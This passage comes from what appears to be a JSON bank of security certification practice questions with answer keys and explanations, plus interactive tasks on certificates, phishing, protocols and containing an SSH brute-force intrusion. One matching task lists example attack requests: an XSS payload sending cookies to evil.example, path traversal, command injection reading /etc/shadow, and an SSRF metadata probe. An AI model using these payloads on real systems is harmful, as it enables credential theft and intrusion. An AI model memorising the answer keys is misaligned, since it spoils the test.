    "Penetration testing"
   ],
   "a": 0,
   "e": "A business impact analysis identifies critical business processes and measures the operational and financial effect of losing them, which sets recovery priorities for continuity planning. A tabletop exercise walks a team through an existing plan in discussion; it tests a plan rather than gathering the impact data a plan is built on.",
   "d": 5
  },
  {
   "id": 220,
   "t": "risk-management",
   "x": "A newly formed risk team starts by listing the company's critical systems and data stores, recording the business stakeholder responsible for each, and noting internal and external threats that could affect them. Nothing has been scored yet. Which phase of risk management is the team in?",
   "o": [
    "Quantitative risk analysis",
    "Qualitative risk analysis",
    "Risk identification",
    "Risk treatment"
   ],
   "a": 2,
   "e": "Risk identification comes first: the team finds its assets, assigns stakeholder ownership, and lists the threats that could affect them before anything is rated. Qualitative risk analysis would rate each risk's likelihood and impact, which the team has not started yet.",
   "d": 5
  },
  {
   "id": 221,
   "t": "risk-management-strategies",
   "x": "Every quarter, the security team presents the top entries in the risk register to the executive committee, showing how each risk has changed since the last review and which treatments still need funding. The committee then approves or redirects the work. What does this practice provide?",
   "o": [
    "A business impact analysis",
    "A qualitative risk assessment",
    "A risk appetite statement",
    "Management oversight of risk"
   ],
   "a": 3,
   "e": "Management oversight means leadership regularly reviews risk information and directs decisions such as funding and priorities, which keeps the risk register in front of the people accountable for it. A risk appetite statement sets how much risk the organization is willing to accept, and it guides these reviews rather than being the review itself.",
   "d": 5
  },
  {
   "id": 222,
   "t": "third-party-risk-assessment",
   "x": "Before choosing a managed security provider, a company reviews each candidate's financial statements, confirms its claimed certifications with the issuing bodies, runs background checks on the staff who would access its network, and interviews current customers. What is the company performing?",
   "o": [
    "A right-to-audit review",
    "Vendor monitoring",
    "Due diligence",
    "A penetration test"
   ],
   "a": 2,
   "e": "Due diligence is the investigation done before selecting a vendor, verifying its claims, finances, and people so the decision rests on facts. Vendor monitoring is the ongoing review that continues after the contract is signed, and this company has not chosen a provider yet.",
   "d": 5
  },
  {
   "id": 223,
   "t": "third-party-risk-assessment",
   "x": "Two years into a contract, a company's vendor management team reviews its payroll provider's latest security assessment results, checks news reports for breaches at the provider, and tracks the provider's financial health each quarter. Which third-party risk activity is this?",
   "o": [
    "Rules of engagement",
    "Due diligence",
    "Vendor selection",
    "Vendor monitoring"
   ],
   "a": 3,
   "e": "Vendor monitoring continues for the life of the relationship, tracking the vendor's security posture, financial stability, and reputation so new risks are caught early. Due diligence is the investigation done before a vendor is selected, while this review happens two years after the contract began.",
   "d": 5
  },
  {
   "id": 224,
   "t": "penetration-testing-d5",
   "x": "During an authorized test of a clinic's network, an outside tester finds a file share containing patient records. The tester needs to know whether to copy a sample as evidence or only record the file path. Which document should answer this question?",
   "o": [
    "Memorandum of understanding",
    "Master services agreement",
    "Service-level agreement",
    "Rules of engagement"
   ],
   "a": 3,
   "e": "The rules of engagement define how a test is run, including scope, timing, and how testers handle sensitive data they discover, so the tester follows what the client approved in advance. A master services agreement sets the overall legal and payment terms between the two companies, not the handling steps for a single test.",
   "d": 5
  },
  {
   "id": 225,
   "t": "third-party-risk-assessment",
   "x": "A company suspects that its offsite backup vendor stopped encrypting stored backups as promised, but the vendor refuses to share evidence or allow an inspection. Which contract clause would have entitled the company to verify the vendor's controls?",
   "o": [
    "Indemnification clause",
    "Termination clause",
    "Right-to-audit clause",
    "Confidentiality clause"
   ],
   "a": 2,
   "e": "A right-to-audit clause gives the customer contractual permission to examine the vendor's controls and records, directly or through an auditor, so refusing an inspection would breach the contract. A confidentiality clause limits what each party may disclose to others; it does not entitle the customer to inspect the vendor's systems.",
   "d": 5
  },
  {
   "id": 226,
   "t": "agreement-types",
   "x": "A company already has a master services agreement with a consulting firm. For a new firewall migration, the two sign a short document listing the deliverables, the sites involved, the schedule, and how completion will be accepted. What is this short document?",
   "o": [
    "Service-level agreement",
    "Non-disclosure agreement",
    "Statement of work",
    "Memorandum of agreement"
   ],
   "a": 2,
   "e": "A statement of work, also called a work order, defines the specific tasks, deliverables, location, and schedule for one project under the broader terms of the master services agreement. A service-level agreement sets ongoing performance measures such as uptime and response times, not the deliverables of a one-time project.",
   "d": 5
  },
  {
   "id": 227,
   "t": "agreement-types",
   "x": "During a vendor evaluation, a bank wants to share its network diagrams and recent security findings with two shortlisted firms. Before sending anything, it needs each firm to promise in a binding contract not to reveal what it sees. Which agreement should each firm sign?",
   "o": [
    "Statement of work",
    "Memorandum of understanding",
    "Non-disclosure agreement",
    "Service-level agreement"
   ],
   "a": 2,
   "e": "A non-disclosure agreement is a legally binding promise to keep shared information confidential, which protects the bank's diagrams and findings during the evaluation. A memorandum of understanding records broad shared intentions, but it is generally not a binding contract, so it would not give the bank enforceable protection.",
   "d": 5
  },
  {
   "id": 228,
   "t": "compliance",
   "x": "A retail chain's agreement with its payment processor requires the processor to pass an annual independent security audit. The processor fails this year's audit, and the retailer invokes a termination clause in the agreement to end the relationship early and claim damages. Which type of non-compliance consequence is the retailer enforcing?",
   "o": [
    "Sanctions",
    "Reputational",
    "Loss of license",
    "Contractual"
   ],
   "a": 3,
   "e": "This is a contractual consequence: the processor broke a term of its agreement, and the retailer is using the remedies the contract provides. Loss of license comes from a regulator or governing body withdrawing permission to operate, and here a private customer is acting under a contract.",
   "d": 5
  },
  {
   "id": 229,
   "t": "compliance",
   "x": "Each year, a public company's chief executive and chief financial officer sign a formal statement to regulators declaring that the company's internal controls over financial reporting are in place and effective. Which compliance monitoring activity is this?",
   "o": [
    "Attestation",
    "Legal hold",
    "Due diligence",
    "Gap analysis"
   ],
   "a": 0,
   "e": "An attestation is a formal statement by an accountable person, usually a senior executive, that the organization meets a compliance requirement, and it makes that person answerable for the claim. Due diligence is the investigation that supports sound decisions, such as checking a vendor before signing, and it does not declare the company's compliance to anyone.",
   "d": 5
  },
  {
   "id": 230,
   "t": "privacy",
   "x": "A dental clinic sends its patients' names and email addresses to an outside service that emails appointment reminders on the clinic's behalf. The service follows the clinic's instructions and may not use the data for any other purpose. What is the service's role under privacy law?",
   "o": [
    "Data owner",
    "Data processor",
    "Data subject",
    "Data controller"
   ],
   "a": 1,
   "e": "A data processor handles personal data on behalf of a controller and follows the controller's instructions, as the reminder service does. The clinic is the data controller, because it decides which data is collected and the purposes it is used for.",
   "d": 5
  },
  {
   "id": 231,
   "t": "privacy",
   "x": "A former customer of an online retailer based in the European Union writes to ask that the company erase her account and everything it stores about her. Which privacy right is she exercising?",
   "o": [
    "Right to restrict processing",
    "Right to opt out",
    "Right to be forgotten",
    "Right to data correction"
   ],
   "a": 2,
   "e": "The right to be forgotten lets a data subject ask an organization to erase the personal data it holds about them, a right that the GDPR provides. Data correction fixes inaccurate personal data, but this customer wants her data removed, not updated.",
   "d": 5
  },
  {
   "id": 232,
   "t": "security-considerations",
   "x": "A former employee sues a company over how a manager handled a complaint. The company's attorneys instruct IT to stop the automatic purge of that manager's email and chat messages, which normally delete after 90 days, until the case ends. What has the company put in place?",
   "o": [
    "A data sovereignty requirement",
    "A legal hold",
    "A data retention schedule",
    "A chain of custody"
   ],
   "a": 1,
   "e": "A legal hold suspends normal deletion so that information relevant to a lawsuit is preserved until the matter is resolved. The 90-day purge is the company's data retention schedule, and the legal hold overrides it for the affected records.",
   "d": 5
  },
  {
   "id": 233,
   "t": "penetration-tests",
   "x": "A company hires a testing firm and gives it the list of internal IP ranges and a standard user account, but no network diagrams, source code, or administrator credentials. Which type of penetration test is this?",
   "o": [
    "A physical penetration test",
    "A known environment test",
    "A partially known environment test",
    "An unknown environment test"
   ],
   "a": 2,
   "e": "A partially known environment test gives testers some information, such as address ranges and a user-level account, while withholding the rest, which models an attacker with limited inside knowledge. A known environment test would include full details such as diagrams, source code, and administrator access.",
   "d": 5
  },
  {
   "id": 234,
   "t": "penetration-tests",
   "x": "During a two-week exercise, the company's red team attacks production systems while the security operations team watches its monitoring tools. The two teams meet daily to compare which attacks were detected and to tune alerts before the next round. Which testing approach is this?",
   "o": [
    "Offensive",
    "Defensive",
    "Integrated",
    "Physical"
   ],
   "a": 2,
   "e": "Integrated testing combines offensive and defensive work, so the red team's attacks and the defenders' detections feed each other and improve controls during the exercise. Offensive testing alone covers the red team's attacks without the shared tuning with the defenders that this exercise includes.",
   "d": 5
  },
  {
   "id": 235,
   "t": "penetration-tests",
   "x": "A client asks its penetration testers which of their reconnaissance activities might appear in the client's firewall and intrusion detection logs. Which activity is most likely to be recorded there?",
   "o": [
    "Reviewing old copies of the company website on an archive service",
    "Reading the company's job postings on a recruiting website",
    "Scanning the public servers to fingerprint their operating systems",
    "Reading employee profiles on a professional networking site"
   ],
   "a": 2,
   "e": "Fingerprinting sends packets directly to the client's systems, which makes it active reconnaissance that firewalls and intrusion detection systems can log. Reading employee profiles, job postings, and archived web pages is passive reconnaissance, which gathers information from third-party sources without touching the client's network.",
   "d": 5
  },
  {
   "id": 236,
   "t": "audits-and-assessments",
   "x": "Ahead of its annual external audit, a company has each department manager complete a structured checklist rating how well their team follows the access control standard, then sends the results to the compliance team. Which type of assessment is this?",
   "o": [
    "Penetration test",
    "Self-assessment",
    "Independent third-party audit",
    "Regulatory examination"
   ],
   "a": 1,
   "e": "A self-assessment is an internal review in which the people responsible for controls evaluate their own compliance, often to find problems before an outside audit. An independent third-party audit is performed by an outside firm with no stake in the results, and here the managers are rating their own teams.",
   "d": 5
  },
  {
   "id": 237,
   "t": "audits-and-assessments",
   "x": "A payroll software provider hires an outside audit firm to examine its security controls. At the end, the firm issues a signed written opinion, which the provider shares with clients, stating whether the controls worked as described during the review period. What is this signed opinion?",
   "o": [
    "A gap analysis",
    "An attestation",
    "A self-assessment",
    "A vulnerability scan report"
   ],
   "a": 1,
   "e": "An attestation is the auditor's formal opinion on whether management's claims about its controls are accurate, and clients rely on it because an independent party signed it. A gap analysis compares current controls with a target framework and lists shortfalls, but it does not certify that existing controls operated as described.",
   "d": 5
  },
  {
   "id": 238,
   "t": "gap-analysis",
   "x": "After acquiring a smaller company, a business compares the acquired firm's account management, access reviews, and logging practices with its own security baseline, rating each area green, yellow, or red to plan the work needed before the networks are joined. Which activity is this?",
   "o": [
    "Penetration testing",
    "Tabletop exercise",
    "Gap analysis",
    "Business impact analysis"
   ],
   "a": 2,
   "e": "A gap analysis compares the current state with a target, here the parent company's baseline, and shows how much work each area needs to reach it. A business impact analysis measures how disruptions to critical processes would affect the business; it does not compare security practices against a baseline.",
   "d": 5
  },
  {
   "id": 239,
   "t": "security-awareness",
   "x": "An employee clicks a link in an email that appears to come from the company's benefits provider and enters her username and password before noticing that the page address looks wrong. What should she do next?",
   "o": [
    "Change her password and delete the email without telling anyone",
    "Wait to see whether any unusual activity appears in her account this week",
    "Forward the email to coworkers so they know not to click the same link",
    "Report what happened to the security team as soon as possible"
   ],
   "a": 3,
   "e": "Prompt reporting lets the security team reset the account, end any sessions the attacker opened, check for misuse, and block the link for everyone else. Changing the password and deleting the email without telling anyone leaves the team unaware, so existing attacker sessions and the same email in other inboxes go unaddressed.",
   "d": 5
  },
  {
   "id": 240,
   "t": "security-awareness",
   "x": "A company's security awareness program has run for a year, and leadership asks for evidence that it has changed how employees behave. Which measurement best answers that request?",
   "o": [
    "The number of security posters displayed in each office building",
    "The total hours of classroom training the awareness team delivered",
    "The number of training modules published in the learning portal",
    "Phishing simulation click rates and report rates compared over time"
   ],
   "a": 3,
   "e": "Click and report rates measure what employees do when they meet a realistic lure, so a falling click rate and a rising report rate show that the training is changing behavior. Hours of classroom training delivered measure the program's activity, not whether anyone acts differently afterward.",
   "d": 5
  },
  {
   "id": 241,
   "t": "user-training",
   "x": "A remote employee's teenage children ask to use her company laptop for homework while she is off duty. The laptop has full disk encryption and endpoint protection. Following common remote work guidance, what should she do?",
   "o": [
    "Allow it as long as she watches what they do",
    "Create a separate local account for the children",
    "Decline and keep the device for her use alone",
    "Allow it while the VPN connection is turned off"
   ],
   "a": 2,
   "e": "Remote work guidance says family and friends should not use systems that are used for work, because their browsing, downloads, and mistakes can expose company data and accounts. A separate local account still puts the children on a company device that holds company data and connects to company systems.",
   "d": 5
  },
  {
   "id": 242,
   "t": "user-training",
   "x": "After a trade show, an engineer finds a free USB charging cable in his conference bag from a vendor he does not recognize. He wants to use it to charge his phone from his work laptop. What should he do?",
   "o": [
    "Hand it to the security team without plugging it in",
    "Use it, because a charging cable cannot carry data",
    "Use it after turning off the laptop's wireless connection",
    "Use it after running a full antivirus scan on the laptop"
   ],
   "a": 0,
   "e": "Cables and removable media from unknown sources can hide electronics that act as a keyboard or deliver malware once connected, so they belong with the security team rather than in a company device. A charging cable can carry data as well as power, and a malicious one can be built to look identical to an ordinary cable.",
   "d": 5
  },
  {
   "id": 243,
   "t": "impersonation-d5",
   "x": "An employee gets a call from someone who says he works for the company's IT help desk and needs the six-digit code from her authenticator app to finish fixing her account. The caller ID shows the help desk's number. What should she do?",
   "o": [
    "Ask the caller for his employee ID number and then read the code",
    "Refuse, hang up, and call the help desk back at its published number",
    "Read the code, but refuse to share her password with the caller",
    "Read the code, since the caller ID matches the help desk's number"
   ],
   "a": 1,
   "e": "Caller ID can be spoofed, and a legitimate help desk does not need a user's one-time code, so she should refuse, verify the request by calling the help desk at its published number, and report the attempt. Trusting the matching caller ID is the mistake the attacker counts on, because the number shown on the screen is easy to fake.",
   "d": 5
  },
  {
   "id": 244,
   "t": "browser-threat-vectors",
   "x": "A user installs a free coupon extension that asks for permission to read and change data on every website. A week later, the user's webmail account sends messages the user never wrote. The password was not changed and MFA is enabled. What most likely gave the attacker access?",
   "o": [
    "The attacker guessed the password and then bypassed MFA by brute force",
    "The extension turned off the browser's certificate warnings",
    "The extension hijacked the signed-in webmail session",
    "The browser's saved form data was sent to the webmail provider"
   ],
   "a": 2,
   "e": "An extension allowed to read and change data on every site can act inside the signed-in webmail tab or take its session token, so the attacker works within the user's session without the password or the MFA prompt. Guessing the password would still leave MFA in the way, and turning off certificate warnings does not give anyone access to the account.",
   "d": 2
  },
  {
   "id": 245,
   "t": "browser-threat-vectors",
   "x": "A web team wants to stop malicious JavaScript injected into its pages from reading users' session cookies. Which cookie attribute should the team set?",
   "o": [
    "Secure",
    "HttpOnly",
    "Max-Age",
    "Domain"
   ],
   "a": 1,
   "e": "HttpOnly keeps a cookie out of reach of client-side scripts, so injected JavaScript cannot read the session cookie through document.cookie. Secure only makes the browser send the cookie over HTTPS, which does not stop a script running in the page from reading it.",
   "d": 2
  },
  {
   "id": 246,
   "t": "network-threat-vectors",
   "x": "Attackers break into a company through the management interface of its internet-facing VPN concentrator, which has not received a firmware update in two years. How should the security team classify the vector the attackers used?",
   "o": [
    "An unpatched network infrastructure device",
    "A message-based phishing campaign",
    "A compromised third-party software update",
    "A malicious removable media device"
   ],
   "a": 0,
   "e": "Routers, firewalls, and VPN concentrators are network infrastructure devices, and an exposed management interface running outdated firmware is a common way in. Nothing in the scenario involves a message, a vendor's update, or removable media.",
   "d": 2
  },
  {
   "id": 247,
   "t": "network-threat-vectors",
   "x": "An attacker compromises a company's load balancer, which terminates TLS for its web servers, and copies the TLS session keys from the device's memory. What can the attacker do with those keys?",
   "o": [
    "Sign new certificates for the company's domain names",
    "Reset user passwords in the company's directory",
    "Disable the host firewalls on the web servers",
    "Decrypt the traffic of those sessions and read users' data"
   ],
   "a": 3,
   "e": "Session keys encrypt the traffic of the sessions they belong to, so anyone holding them can decrypt that traffic, which makes TLS-terminating devices valuable targets on the network. Signing certificates needs a CA's private key, and the keys give no control over the directory or the web servers' firewalls.",
   "d": 2
  },
  {
   "id": 248,
   "t": "remote-access-threat-vectors",
   "x": "A scan of a company's public IP addresses finds TCP port 3389 open on an accounting server. Which action best reduces the risk this creates?",
   "o": [
    "Turn on detailed Remote Desktop logging and review the logs weekly",
    "Require users to change their passwords every 30 days",
    "Close the port and allow Remote Desktop only through the company VPN",
    "Move Remote Desktop to a different TCP port above 10000"
   ],
   "a": 2,
   "e": "Port 3389 is Remote Desktop, and exposing it to the internet invites password attacks and exploits, so the fix is to stop exposing it and reach it only through a VPN. A different port is found by scans within minutes, and password changes or logging do not remove the exposure.",
   "d": 2
  },
  {
   "id": 249,
   "t": "remote-access-threat-vectors",
   "x": "A help desk supports remote users with VNC. A review finds that every VNC server uses the same shared password and that sessions are not encrypted. Which change best addresses both findings?",
   "o": [
    "Tunnel VNC through SSH or a VPN and require individual accounts",
    "Rotate the shared password monthly and limit VNC to business hours",
    "Run VNC on a nonstandard port and hide it from scans",
    "Allow VNC connections only from the help desk's own subnet"
   ],
   "a": 0,
   "e": "Tunneling VNC through SSH or a VPN encrypts the sessions, and individual accounts remove the shared password and make each session traceable to a person. Rotating the shared password, changing the port, or limiting where connections come from leaves the traffic unencrypted or the password shared.",
   "d": 2
  },
  {
   "id": 250,
   "t": "endpoint-threat-vectors",
   "x": "An EDR alert shows PowerShell running a Base64-encoded command that downloads a script from an unfamiliar domain and runs it in memory. No new executable files were written to disk. Which technique does this describe?",
   "o": [
    "A logic bomb in a scheduled task",
    "Living off the land with built-in tools",
    "A macro virus in an Office attachment",
    "A rootkit in the boot sector"
   ],
   "a": 1,
   "e": "Living off the land uses tools that already exist on the endpoint, such as PowerShell, so the attack leaves few new files for antivirus to find. A logic bomb, a macro virus, and a boot sector rootkit all depend on malicious code stored on the system, which this alert does not show.",
   "d": 2
  },
  {
   "id": 251,
   "t": "endpoint-threat-vectors",
   "x": "A laptop registered as a trusted device in the company's identity platform is stolen. Sign-ins from trusted devices skip the MFA prompt. What should the security team do first after the theft is reported?",
   "o": [
    "Reimage the laptop as soon as it is recovered",
    "Reset the passwords of every employee in the company right away",
    "Turn off MFA until the investigation is complete",
    "Remove the laptop from the trusted devices and revoke its sessions"
   ],
   "a": 3,
   "e": "A trusted device is a way in without MFA, so the first step is to remove its trust and end any sessions it holds. Resetting every password is broader than needed, the laptop may never be recovered, and turning off MFA would weaken every other account.",
   "d": 2
  }
 ],
 "pbqs": [
  {
   "kind": "match",
   "t": "certificates",
   "title": "Choose the certificate feature",
   "scen": "A PKI administrator is working through five certificate requests from application teams. Match each request to the certificate type or service that meets it. Not all options will be used.",
   "choices": [
    "Wildcard certificate",
    "Subject alternative name (SAN)",
    "OCSP stapling",
    "Certificate signing request (CSR)",
    "Certificate revocation list (CRL)",
    "Self-signed certificate",
    "Key escrow"
   ],
   "items": [
    {
     "l": "One certificate must cover shop.example.com, api.example.com, and any other first-level subdomain of example.com added later",
     "a": 0
    },
    {
     "l": "One certificate must cover both example.com and example.net",
     "a": 1
    },
    {
     "l": "Clients should receive the certificate's revocation status from the web server during the TLS handshake",
     "a": 2
    },
    {
     "l": "A team has generated a key pair and needs a public CA to issue a certificate without the private key leaving its server",
     "a": 3
    },
    {
     "l": "A lab server needs TLS for internal testing only, and no CA should be involved",
     "a": 5
    }
   ]
  },
  {
   "kind": "order",
   "t": "change-management",
   "title": "Take the change through approval",
   "scen": "A systems team needs to replace the firewall rule set on a production cluster. Put the change management steps in the order the team should complete them.",
   "steps": [
    "Submit a change request that describes the change and its purpose",
    "Complete an impact analysis and write a backout plan",
    "Obtain approval from the change advisory board",
    "Implement the change during the scheduled maintenance window",
    "Verify the result and update the network diagrams and documentation"
   ]
  },
  {
   "kind": "match",
   "t": "phishing",
   "title": "Name the social engineering technique",
   "scen": "The security awareness team is classifying five incidents that employees reported this quarter. Match each report to the technique the attacker used. Not all techniques will be used.",
   "choices": [
    "Smishing",
    "Vishing",
    "Quishing",
    "Whaling",
    "Deepfake",
    "Watering hole attack"
   ],
   "items": [
    {
     "l": "A text message says a parcel is held at customs and links to a page that asks for a card number",
     "a": 0
    },
    {
     "l": "A caller who says he works on the bank's fraud team asks the employee to read back a one-time code",
     "a": 1
    },
    {
     "l": "A poster in the break room has a QR code that opens a fake benefits sign-in page",
     "a": 2
    },
    {
     "l": "An email written for the CFO, naming a pending acquisition, asks her to sign in to a fake board portal",
     "a": 3
    },
    {
     "l": "A video call shows what looks and sounds like the CEO ordering an urgent transfer, but the CEO never joined the call",
     "a": 4
    }
   ]
  },
  {
   "kind": "hotspot",
   "t": "indicators-of-compromise",
   "title": "Spot the compromised hosts",
   "scen": "A SOC analyst is reviewing a summary of overnight activity for five internal hosts. Two of them show indicators of compromise that justify isolating them now.",
   "prompt": "Select the TWO hosts that show indicators of compromise.",
   "nodes": [
    {
     "id": "fw",
     "x": 6,
     "y": 31,
     "label": "Edge firewall",
     "icon": "firewall"
    },
    {
     "id": "sw",
     "x": 30,
     "y": 31,
     "label": "Core switch",
     "icon": "switch"
    },
    {
     "id": "hr",
     "x": 58,
     "y": 8,
     "label": "HR-PC-07",
     "sub": "Hourly bursts of DNS TXT queries",
     "icon": "pc"
    },
    {
     "id": "file",
     "x": 58,
     "y": 31,
     "label": "FILE-01",
     "sub": "Backup job completed",
     "icon": "server"
    },
    {
     "id": "dev",
     "x": 58,
     "y": 54,
     "label": "DEV-PC-12",
     "sub": "New local admin at 03:12",
     "icon": "pc"
    },
    {
     "id": "prn",
     "x": 86,
     "y": 19,
     "label": "PRN-02",
     "sub": "Toner low",
     "icon": "printer"
    },
    {
     "id": "web",
     "x": 86,
     "y": 43,
     "label": "WEB-01",
     "sub": "CPU 70% at peak hours",
     "icon": "server"
    }
   ],
   "edges": [
    [
     "fw",
     "sw"
    ],
    [
     "sw",
     "hr"
    ],
    [
     "sw",
     "file"
    ],
    [
     "sw",
     "dev"
    ],
    [
     "sw",
     "prn"
    ],
    [
     "sw",
     "web"
    ]
   ],
   "targets": [
    "hr",
    "dev"
   ]
  },
  {
   "kind": "match",
   "t": "application-attacks",
   "title": "Read the attack in the web log",
   "scen": "A web application firewall flagged five requests in the access log of a customer portal. Match each request to the attack it attempts. Not all attacks will be used.",
   "choices": [
    "SQL injection",
    "Cross-site scripting",
    "Directory traversal",
    "Command injection",
    "Server-side request forgery",
    "Replay attack",
    "Cross-site request forgery"
   ],
   "items": [
    {
     "l": "GET /search?q=' OR 1=1--",
     "a": 0
    },
    {
     "l": "GET /comment?text=<script>fetch('https://evil.example/?c='+document.cookie)</script>",
     "a": 1
    },
    {
     "l": "GET /download?file=../../../../etc/passwd",
     "a": 2
    },
    {
     "l": "GET /tools/ping?host=10.0.0.5;cat /etc/shadow",
     "a": 3
    },
    {
     "l": "GET /preview?url=http://169.254.169.254/latest/meta-data/",
     "a": 4
    }
   ]
  },
  {
   "kind": "config",
   "t": "secure-protocols",
   "title": "Replace the insecure protocols",
   "scen": "An audit found cleartext protocols in use across the company. Select the secure protocol the new service policy requires for each use.",
   "panel": "Service Policy · Approved Protocols",
   "fields": [
    {
     "id": "admin",
     "label": "Remote administration of Linux servers",
     "type": "select",
     "options": [
      "Telnet",
      "SSH",
      "rlogin",
      "HTTP"
     ],
     "answer": 1
    },
    {
     "id": "transfer",
     "label": "File transfers to a business partner",
     "type": "select",
     "options": [
      "FTP",
      "TFTP",
      "SFTP",
      "SMB version 1"
     ],
     "answer": 2
    },
    {
     "id": "directory",
     "label": "Directory queries from applications",
     "type": "select",
     "options": [
      "LDAP without TLS",
      "LDAPS",
      "Anonymous LDAP bind",
      "NetBIOS"
     ],
     "answer": 1
    },
    {
     "id": "monitor",
     "label": "Network device monitoring",
     "type": "select",
     "options": [
      "SNMPv1",
      "SNMPv2c",
      "SNMPv3 with authentication and encryption",
      "Syslog over UDP"
     ],
     "answer": 2
    },
    {
     "id": "mail",
     "label": "Email retrieval by mobile clients",
     "type": "select",
     "options": [
      "POP3",
      "IMAP on port 143",
      "IMAPS",
      "SMTP"
     ],
     "answer": 2
    }
   ]
  },
  {
   "kind": "hotspot",
   "t": "other-infrastructure-concepts",
   "title": "Isolate the plant floor systems",
   "scen": "A manufacturer's industrial control systems share a flat network with its office systems. The security team is moving the industrial systems to their own isolated segment.",
   "prompt": "Select the THREE systems that belong on the isolated industrial control segment.",
   "nodes": [
    {
     "id": "fw",
     "x": 6,
     "y": 31,
     "label": "Edge firewall",
     "icon": "firewall"
    },
    {
     "id": "sw",
     "x": 30,
     "y": 31,
     "label": "Core switch",
     "icon": "switch"
    },
    {
     "id": "plc",
     "x": 58,
     "y": 8,
     "label": "PLC",
     "sub": "Packaging line controller",
     "icon": "server"
    },
    {
     "id": "hmi",
     "x": 58,
     "y": 31,
     "label": "HMI panel",
     "sub": "Operator touchscreen",
     "icon": "pc"
    },
    {
     "id": "scada",
     "x": 58,
     "y": 54,
     "label": "SCADA server",
     "sub": "Supervisory control",
     "icon": "server"
    },
    {
     "id": "fin",
     "x": 86,
     "y": 14,
     "label": "Finance PC",
     "icon": "pc"
    },
    {
     "id": "mail",
     "x": 86,
     "y": 34,
     "label": "Mail server",
     "icon": "server"
    },
    {
     "id": "prn",
     "x": 86,
     "y": 54,
     "label": "Office printer",
     "icon": "printer"
    }
   ],
   "edges": [
    [
     "fw",
     "sw"
    ],
    [
     "sw",
     "plc"
    ],
    [
     "sw",
     "hmi"
    ],
    [
     "sw",
     "scada"
    ],
    [
     "sw",
     "fin"
    ],
    [
     "sw",
     "mail"
    ],
    [
     "sw",
     "prn"
    ]
   ],
   "targets": [
    "plc",
    "hmi",
    "scada"
   ]
  },
  {
   "kind": "match",
   "t": "resiliency",
   "title": "Match the recovery requirement",
   "scen": "A continuity planner is choosing recovery options for five requirements from the business impact analysis. Match each requirement to the option that meets it. Not all options will be used.",
   "choices": [
    "Hot site",
    "Warm site",
    "Cold site",
    "Full backup",
    "Incremental backup",
    "Differential backup",
    "Snapshot"
   ],
   "items": [
    {
     "l": "Operations must resume within minutes of losing the primary data center",
     "a": 0
    },
    {
     "l": "The lowest-cost site: space and power only, with equipment brought in after a disaster",
     "a": 2
    },
    {
     "l": "A restore should need only the last full backup and the single most recent backup taken since it",
     "a": 5
    },
    {
     "l": "Each nightly job copies only the data that changed since the previous night's job",
     "a": 4
    },
    {
     "l": "Capture a virtual machine's state immediately before a risky upgrade so it can be rolled back",
     "a": 6
    }
   ]
  },
  {
   "kind": "config",
   "t": "wireless-security-settings",
   "title": "Secure the staff and guest Wi-Fi",
   "scen": "A branch office's wireless controller still has its installation defaults. Configure it so staff authenticate individually and guests reach only the internet.",
   "panel": "Wireless Controller · Security",
   "fields": [
    {
     "id": "mode",
     "label": "Staff SSID security mode",
     "type": "select",
     "options": [
      "Open",
      "WPA2-Personal with TKIP",
      "WPA3-Enterprise",
      "WEP"
     ],
     "answer": 2
    },
    {
     "id": "auth",
     "label": "Staff authentication",
     "type": "select",
     "options": [
      "Shared passphrase",
      "802.1X with a RADIUS server",
      "MAC address filtering",
      "Captive portal"
     ],
     "answer": 1
    },
    {
     "id": "guestnet",
     "label": "Guest network placement",
     "type": "select",
     "options": [
      "Same VLAN as staff",
      "Separate VLAN with internet-only access",
      "Bridged to the server VLAN",
      "No VLAN tagging"
     ],
     "answer": 1
    },
    {
     "id": "isolation",
     "label": "Client isolation on the guest SSID",
     "type": "toggle",
     "answer": true,
     "initial": false
    },
    {
     "id": "wps",
     "label": "Wi-Fi Protected Setup (WPS)",
     "type": "toggle",
     "answer": false,
     "initial": true
    }
   ]
  },
  {
   "kind": "terminal",
   "t": "log-data",
   "title": "Contain the brute-force login",
   "scen": "The SIEM raised an alert for repeated SSH logins against a public web server. You have a shell on the server as a sudo user. Confirm what happened in the authentication log, cut the attacker off, and lock the compromised account.",
   "host": "analyst@web02:~$ ",
   "tasks": [
    {
     "prompt": "Show the last 20 lines of the authentication log, /var/log/auth.log.",
     "accept": [
      "tail -n 20 /var/log/auth\\.log",
      "(?:sudo )?tail (?:-n ?20|-20|--lines[= ]20) /var/log/auth\\.log",
      "(?:sudo )?cat /var/log/auth\\.log \\| tail (?:-n ?20|-20|--lines[= ]20)"
     ],
     "output": "Dec 14 03:02:31 web02 sshd[4402]: Failed password for admin from 198.51.100.23 port 52004 ssh2\nDec 14 03:02:33 web02 sshd[4402]: Connection closed by authenticating user admin 198.51.100.23 port 52004 [preauth]\nDec 14 03:02:40 web02 sshd[4410]: pam_unix(sshd:auth): authentication failure; logname= uid=0 euid=0 tty=ssh ruser= rhost=198.51.100.23  user=admin\nDec 14 03:02:44 web02 sshd[4410]: Accepted password for admin from 198.51.100.23 port 52011 ssh2\nDec 14 03:02:44 web02 sshd[4410]: pam_unix(sshd:session): session opened for user admin(uid=1001) by (uid=0)\nDec 14 03:02:45 web02 systemd-logind[612]: New session 88 of user admin.\n(14 earlier lines trimmed; they are failed attempts from the same address)"
    },
    {
     "prompt": "Count the lines in /var/log/auth.log that mention 198.51.100.23.",
     "accept": [
      "grep -c 198\\.51\\.100\\.23 /var/log/auth\\.log",
      "(?:sudo )?grep (?:-c|--count)(?: -[wF]+)? ([\"']?)198\\\\?\\.51\\\\?\\.100\\\\?\\.23\\1 /var/log/auth\\.log",
      "(?:sudo )?(?:grep(?: -[wF]+)? ([\"']?)198\\\\?\\.51\\\\?\\.100\\\\?\\.23\\1 /var/log/auth\\.log|cat /var/log/auth\\.log \\| grep(?: -[wF]+)? ([\"']?)198\\\\?\\.51\\\\?\\.100\\\\?\\.23\\2) \\| wc -l"
     ],
     "hint": "grep can count matching lines on its own.",
     "output": "4126"
    },
    {
     "prompt": "Block new connections from 198.51.100.23 with ufw, placing the rule ahead of the existing rule that allows SSH.",
     "accept": [
      "sudo ufw insert 1 deny from 198\\.51\\.100\\.23",
      "sudo ufw (?:insert 1|prepend) (?:deny|reject)(?: in)? from 198\\.51\\.100\\.23(?:/32)?(?: to any)?"
     ],
     "hint": "A deny rule added at the end of the list never takes effect, because the allow rule for SSH matches first.",
     "output": "Rule inserted"
    },
    {
     "prompt": "Blocking new connections does not end the session that is already open. End it by stopping sshd process 4410.",
     "accept": [
      "sudo kill 4410",
      "sudo kill(?: -9| -KILL| -SIGKILL| -15| -TERM| -SIGTERM| -s (?:KILL|TERM|SIGKILL|SIGTERM|9|15))? 4410"
     ],
     "output": "(The admin session from 198.51.100.23 is closed.)"
